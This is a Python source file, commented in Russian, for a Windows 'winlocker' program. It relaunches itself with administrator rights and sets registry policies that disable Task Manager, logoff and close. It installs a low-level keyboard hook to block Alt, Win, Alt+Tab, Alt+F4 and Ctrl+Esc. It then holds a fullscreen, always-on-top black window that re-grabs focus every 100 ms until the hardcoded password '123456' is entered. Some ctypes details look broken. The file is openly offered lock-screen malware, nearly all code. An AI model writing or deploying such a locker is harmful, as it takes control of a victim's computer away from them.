import os
import sys
import ctypes
import winreg
from tkinter import Tk, Label, Button, Entry, messagebox
import threading

# --- Скрытие окна консоли и повышение привилегий ---
def set_admin_and_hide():
    try:
        # Попытка включить привилегию SeShutdownPrivilege для перезагрузки/выключения
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 0)
        sys.exit(0)
    except:
        pass

# --- Блокировка системы через реестр (Task Manager, Taskbar и прочее) ---
def lock_system_registry():
    try:
        # Отключение Диспетчера задач
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        
        # Отключение панели задач (taskbar)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "NoClose", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "NoLogOff", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        
        # Запрет на Alt+F4 и Win клавиши делаются через хуки клавиатуры ниже
    except Exception as e:
        pass # Игнорируем ошибки доступа, продолжаем выполнение

# --- Разблокировка системы (если пароль верный) ---
def unlock_system_registry():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(key)
        
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "NoClose")
        winreg.DeleteValue(key, "NoLogOff")
        winreg.CloseKey(key)
        os._exit(0)
    except Exception as e:
        os._exit(0)

# --- Блокировка клавиатурных комбинаций через низкоуровневый хук ---
def keyboard_hook_proc(nCode, wParam, lParam):
    if nCode >= 0:
        # Блокируем Alt (VK_MENU = 0x12), Win (VK_LWIN = 0x5B, VK_RWIN = 0x5C), Ctrl+Alt+Del, Alt+F4
        if wParam in [0x0104, 0x0105]: # WM_SYSKEYDOWN, WM_SYSKEYUP
            vkCode = ctypes.cast(lParam, ctypes.POINTER(ctypes.c_int))[0]
            if vkCode == 0x12: # Alt
                return 1
            if vkCode == 0x5B or vkCode == 0x5C: # Win
                return 1
            if vkCode == 0x73: # F4 (Alt+F4)
                return 1
            if vkCode == 0x2E: # Del (Ctrl+Alt+Del)
                return 1
        # Блокируем Ctrl+Esc, Alt+Tab, Alt+Shift+Tab
        if wParam == 0x0100: # WM_KEYDOWN
            vkCode = ctypes.cast(lParam, ctypes.POINTER(ctypes.c_int))[0]
            if vkCode == 0x1B: # Esc (Ctrl+Esc)
                if (ctypes.windll.user32.GetAsyncKeyState(0x11) & 0x8000):
                    return 1
            if vkCode == 0x09: # Tab (Alt+Tab)
                if (ctypes.windll.user32.GetAsyncKeyState(0x12) & 0x8000):
                    return 1
    return ctypes.windll.user32.CallNextHookEx(None, nCode, wParam, lParam)

# --- Главный класс окна винлокера ---
class WinLockerApp:
    def __init__(self):
        self.root = Tk()
        self.root.title("System Locked")
        self.root.attributes('-fullscreen', True)
        self.root.attributes('-topmost', True)
        self.root.configure(bg='black')
        self.root.overrideredirect(True) # Убираем стандартные границы с кнопками закрытия
        self.root.protocol("WM_DELETE_WINDOW", self.disable_event)
        
        # Захватываем фокус и блокируем переключение
        self.root.focus_force()
        self.root.grab_set()
        
        # Сообщение на экране
        self.label = Label(self.root, text="Компьютер заблокирован", font=("Arial", 36), fg="red", bg="black")
        self.label.pack(pady=100)
        
        self.entry = Entry(self.root, show="*", font=("Arial", 20))
        self.entry.pack(pady=20)
        self.entry.bind("<Return>", self.check_password)
        
        self.button = Button(self.root, text="Разблокировать", command=self.check_password_entry, font=("Arial", 16))
        self.button.pack(pady=20)
        
        # Запускаем клавиатурный хук в отдельном потоке
        self.hook_thread = threading.Thread(target=self.set_hook, daemon=True)
        self.hook_thread.start()
        
        # Устанавливаем автоматический захват фокуса каждые 100 мс для предотвращения Alt+Tab
        self.keep_focus()
        
        self.root.mainloop()
    
    def disable_event(self):
        pass # Запрещаем закрытие окна любым способом
    
    def keep_focus(self):
        try:
            if self.root.winfo_exists():
                self.root.lift()
                self.root.focus_force()
                self.root.after(100, self.keep_focus)
        except:
            pass
    
    def set_hook(self):
        func_type = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int, ctypes.c_wparam, ctypes.c_wparam)
        hook_proc = func_type(keyboard_hook_proc)
        ctypes.windll.user32.SetWindowsHookExW(13, hook_proc, None, 0) # 13 = WH_KEYBOARD_LL
        import pythoncom
        pythoncom.CoInitialize()
        import win32api
        win32api.PumpMessages()
    
    def check_password_entry(self):
        self.check_password(None)
    
    def check_password(self, event):
        if self.entry.get() == "123456":  # <-- ПАРОЛЬ МОЖНО ИЗМЕНИТЬ
            unlock_system_registry()
        else:
            self.entry.delete(0, 'end')

# --- Точка входа ---
if __name__ == "__main__":
    set_admin_and_hide()  # Запрос прав администратора
    lock_system_registry()
    app = WinLockerApp()